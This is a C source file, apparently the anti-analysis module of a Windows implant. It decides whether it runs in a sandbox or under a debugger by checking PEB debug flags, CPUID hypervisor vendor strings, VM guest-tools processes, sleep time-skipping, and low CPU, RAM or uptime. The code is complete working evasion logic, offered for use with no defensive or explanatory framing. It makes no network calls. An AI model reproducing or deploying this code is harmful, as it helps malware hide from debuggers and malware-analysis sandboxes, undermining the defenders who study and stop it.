/**
 * Sandbox / analysis environment detection.
 *
 * Strong indicators (any one is sufficient):
 *   - PEB BeingDebugged or NtGlobalFlag heap-debug bits
 *   - CPUID hypervisor vendor string for known VM platforms
 *   - Guest-tools processes running (vmtoolsd, VBoxService, qemu-ga, ...)
 *   - Sleep(200ms) returning significantly early (sandbox time-skipping)
 *
 * Weak indicators (two or more required):
 *   - fewer than 2 logical CPUs
 *   - less than 2 GB physical RAM
 *   - system uptime under 10 minutes
 */

#include "sandbox.h"
#include <cpuid.h>
#include <tlhelp32.h>
#include <string.h>
#include <stdio.h>

// Case-insensitive ASCII substring match.
static BOOL ContainsAsciiCI(LPCSTR haystack, LPCSTR needle) {
    if (!haystack || !needle) return FALSE;

    SIZE_T nLen = 0;
    for (LPCSTR p = needle; *p; p++) nLen++;
    if (nLen == 0) return FALSE;

    for (LPCSTR p = haystack; *p; p++) {
        if (*p != *needle) continue;

        SIZE_T i = 0;
        while (i < nLen && p[i] != 0) {
            CHAR a = p[i];
            CHAR b = needle[i];
            if (a >= 'A' && a <= 'Z') a += 32;
            if (b >= 'A' && b <= 'Z') b += 32;
            if (a != b) break;
            i++;
        }
        if (i == nLen) return TRUE;
    }
    return FALSE;
}

static BOOL CheckDebugger(VOID) {
#ifdef _WIN64
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    if (!pPeb) return FALSE;
    if (pPeb->BeingDebugged) return TRUE;

    // NtGlobalFlag: FLG_HEAP_ENABLE_TAIL_CHECK | FLG_HEAP_ENABLE_FREE_CHECK |
    // FLG_HEAP_VALIDATE_PARAMETERS (0x70) are set under a debugger.
#ifdef _WIN64
    DWORD dwNtGlobalFlag = *(PDWORD)((PBYTE)pPeb + 0xBC);
#else
    DWORD dwNtGlobalFlag = *(PDWORD)((PBYTE)pPeb + 0x68);
#endif
    return (dwNtGlobalFlag & 0x70) != 0;
}

static BOOL CheckVmVendor(VOID) {
    unsigned int uEax = 0, uEbx = 0, uEcx = 0, uEdx = 0;

    __cpuid_count(1, 0, uEax, uEbx, uEcx, uEdx);
    if (!(uEcx & (1u << 31))) return FALSE;  // hypervisor bit not set

    __cpuid_count(0x40000000, 0, uEax, uEbx, uEcx, uEdx);
    CHAR szVendor[13] = { 0 };
    memcpy(szVendor, &uEbx, 4);
    memcpy(szVendor + 4, &uEcx, 4);
    memcpy(szVendor + 8, &uEdx, 4);

    // "Microsoft Hv" (Hyper-V / VBS) is intentionally ignored — it is
    // present on many normal Windows 11 hosts.
    static const LPCSTR g_VmNames[] = {
        "vmware", "vbox", "kvm", "tcg", "qemu", "xen", "prl"
    };
    for (SIZE_T i = 0; i < sizeof(g_VmNames) / sizeof(g_VmNames[0]); i++) {
        if (ContainsAsciiCI(szVendor, g_VmNames[i])) return TRUE;
    }
    return FALSE;
}

static BOOL CheckVmProcesses(VOID) {
    static const WCHAR* g_VmProcs[] = {
        L"vmtoolsd.exe", L"vboxservice.exe", L"vboxtray.exe",
        L"qemu-ga.exe", L"prl_tools.exe", L"prl_cc.exe"
    };
    PROCESSENTRY32W pe = { .dwSize = sizeof(PROCESSENTRY32W) };
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return FALSE;

    BOOL bFound = FALSE;
    if (Process32FirstW(hSnap, &pe)) {
        do {
            for (SIZE_T i = 0; i < sizeof(g_VmProcs) / sizeof(g_VmProcs[0]); i++) {
                if (_wcsicmp(pe.szExeFile, g_VmProcs[i]) == 0) {
                    bFound = TRUE;
                    break;
                }
            }
            if (bFound) break;
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return bFound;
}

static BOOL CheckTiming(VOID) {
    ULONGLONG ullStart = GetTickCount64();
    Sleep(200);
    ULONGLONG ullElapsed = GetTickCount64() - ullStart;
    return ullElapsed < 150;
}

DWORD DetectSandbox(VOID) {
    DWORD dwMask = 0;

    if (CheckDebugger())    dwMask |= SANDBOX_DEBUGGER;
    if (CheckVmVendor())    dwMask |= SANDBOX_VM_VENDOR;
    if (CheckVmProcesses()) dwMask |= SANDBOX_VM_PROCESS;
    if (CheckTiming())      dwMask |= SANDBOX_TIMING;

    SYSTEM_INFO si = { 0 };
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) dwMask |= SANDBOX_LOW_CPU;

    MEMORYSTATUSEX ms = { 0 };
    ms.dwLength = sizeof(ms);
    if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024)
        dwMask |= SANDBOX_LOW_RAM;

    if (GetTickCount64() < 10ULL * 60 * 1000)
        dwMask |= SANDBOX_LOW_UPTIME;

    return dwMask;
}

BOOL IsSandboxed(DWORD dwMask) {
    if (dwMask & (SANDBOX_DEBUGGER | SANDBOX_VM_VENDOR | SANDBOX_VM_PROCESS | SANDBOX_TIMING))
        return TRUE;

    DWORD dwWeak = 0;
    if (dwMask & SANDBOX_LOW_CPU)    dwWeak++;
    if (dwMask & SANDBOX_LOW_RAM)    dwWeak++;
    if (dwMask & SANDBOX_LOW_UPTIME) dwWeak++;
    return dwWeak >= 2;
}

VOID SandboxReport(VOID) {
    DWORD dwMask = DetectSandbox();

    if (dwMask == 0) {
        IMPLANT_PRINT("    [*] Sandbox checks: no indicators\n");
        return;
    }
    if (dwMask & SANDBOX_DEBUGGER)   IMPLANT_PRINT("    [!] Debugger detected (PEB)\n");
    if (dwMask & SANDBOX_VM_VENDOR)  IMPLANT_PRINT("    [!] VM hypervisor vendor detected (CPUID)\n");
    if (dwMask & SANDBOX_VM_PROCESS) IMPLANT_PRINT("    [!] VM guest-tools process detected\n");
    if (dwMask & SANDBOX_TIMING)     IMPLANT_PRINT("    [!] Sleep timing anomaly (time skipping)\n");
    if (dwMask & SANDBOX_LOW_CPU)    IMPLANT_PRINT("    [*] Weak: < 2 logical CPUs\n");
    if (dwMask & SANDBOX_LOW_RAM)    IMPLANT_PRINT("    [*] Weak: < 2 GB RAM\n");
    if (dwMask & SANDBOX_LOW_UPTIME) IMPLANT_PRINT("    [*] Weak: uptime < 10 minutes\n");
    IMPLANT_PRINT("    [%c] Verdict: %s (mask 0x%lX)\n",
                  IsSandboxed(dwMask) ? '!' : '+',
                  IsSandboxed(dwMask) ? "SANDBOX" : "clean", dwMask);
}
